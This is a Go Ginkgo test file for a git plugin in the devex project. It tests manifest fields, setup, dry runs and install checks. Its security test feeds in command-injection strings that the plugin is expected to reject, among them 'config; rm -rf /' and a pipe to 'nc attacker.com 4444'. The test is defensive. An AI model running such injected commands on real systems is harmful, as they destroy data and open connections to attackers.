package main_test

import (
	"context"
	"encoding/json"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
	main "github.com/jameswlane/devex/packages/tool-git"
)

var _ = Describe("Git Tool", func() {
	var plugin *main.GitPlugin

	BeforeEach(func() {
		plugin = main.NewGitPlugin()
	})

	Describe("Manifest and Protocol v2", func() {
		It("exposes protocol v2 manifest fields", func() {
			info := plugin.Info()
			Expect(info.APIVersion).To(Equal(sdk.APIVersion))
			Expect(info.Name).To(Equal("tool-git"))
			Expect(info.Provides).To(Equal([]string{"git"}))
			Expect(info.Roles).To(Equal([]string{"vcs"}))
			Expect(info.SupportsDescribe).To(BeTrue())
		})

		It("refuses requests with a mismatched api_version", func() {
			req := sdktest.NewRequest("status").
				APIVersion(sdk.APIVersion + 1).
				Build()
			_, err := sdktest.RunProvider(context.Background(), plugin, req)
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("API version"))
		})

		It("returns a schema response for the built-in schema command", func() {
			resp, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandSchema).Build())
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Results).NotTo(BeEmpty())
		})

		It("describes setup and config without executing git", func() {
			recorder := sdktest.NewRecorder(GinkgoT(), "git")

			desc, err := sdktest.DescribeProvider(context.Background(), plugin, sdktest.NewRequest("setup").
				Settings(main.GitSettings{
					Name:     "Ada Lovelace",
					Email:    "ada@example.com",
					Defaults: true,
				}).Build())
			Expect(err).NotTo(HaveOccurred())
			Expect(desc.Validate()).To(Succeed())
			Expect(desc.Actions).To(HaveLen(3))
			Expect(recorder.Calls("git")).To(BeEmpty())
		})

		It("emits structured progress and result data for setup", func() {
			recorder := sdktest.NewRecorder(GinkgoT(), "git")
			req := sdktest.NewRequest("setup").
				Settings(map[string]any{
					"parameters": map[string]any{
						"git_full_name": "Ada Lovelace",
						"git_email":     "ada@example.com",
					},
				}).Build()

			resp, err := sdktest.RunProvider(context.Background(), plugin, req)
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Progress).NotTo(BeEmpty())
			Expect(resp.Results).To(HaveLen(1))
			Expect(resp.Results[0].Item).To(Equal("git"))
			Expect(resp.Results[0].Status).To(Equal(sdk.StatusInstalled))
			Expect(resp.Results[0].Changes).To(HaveLen(2))

			var data map[string]any
			Expect(json.Unmarshal(resp.Results[0].Data, &data)).To(Succeed())
			Expect(data["user_name"]).To(Equal("Ada Lovelace"))
			Expect(data["user_email"]).To(Equal("ada@example.com"))
			Expect(data["configured"]).To(BeTrue())
			Expect(recorder.Calls("git")).To(Equal([]sdktest.Call{
				{Args: []string{"config", "--global", "user.name", "Ada Lovelace"}},
				{Args: []string{"config", "--global", "user.email", "ada@example.com"}},
			}))
		})

		It("supports dry_run for setup without running git", func() {
			recorder := sdktest.NewRecorder(GinkgoT(), "git")
			req := sdktest.NewRequest("setup").
				Settings(main.GitSettings{Name: "Ada", Email: "ada@example.com"}).
				DryRun(true).
				Build()
			resp, err := sdktest.RunProvider(context.Background(), plugin, req)
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Results).To(HaveLen(1))
			Expect(resp.Results[0].Status).To(Equal(sdk.StatusPlanned))
			Expect(recorder.Calls("git")).To(BeEmpty())
		})

		It("reports git installation status via is-installed", func() {
			recorder := sdktest.NewRecorder(GinkgoT(), "git")
			recorder.Script("git", []string{"--version"}, sdktest.Response{Stdout: "git version 2.43.0\n"})

			resp, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandIsInstalled).Build())
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Results).To(HaveLen(1))
			Expect(resp.Results[0].Status).To(Equal(sdk.StatusInstalled))
			Expect(resp.Results[0].Version).To(Equal("git version 2.43.0"))
		})
	})

	Describe("Execute", func() {
		Context("with invalid commands", func() {
			It("should return error for unknown command", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("invalid-command").Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("unknown command"))
			})
		})
	})

	Describe("Security", func() {
		Context("command validation", func() {
			It("should reject commands with dangerous characters", func() {
				dangerousCommands := []string{
					"config; rm -rf /",
					"aliases && curl malicious.com",
					"status | nc attacker.com 4444",
				}

				for _, cmd := range dangerousCommands {
					_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(cmd).Build())
					Expect(err).To(HaveOccurred())
					Expect(err.Error()).To(ContainSubstring("potentially dangerous character"))
				}
			})
		})
	})
})
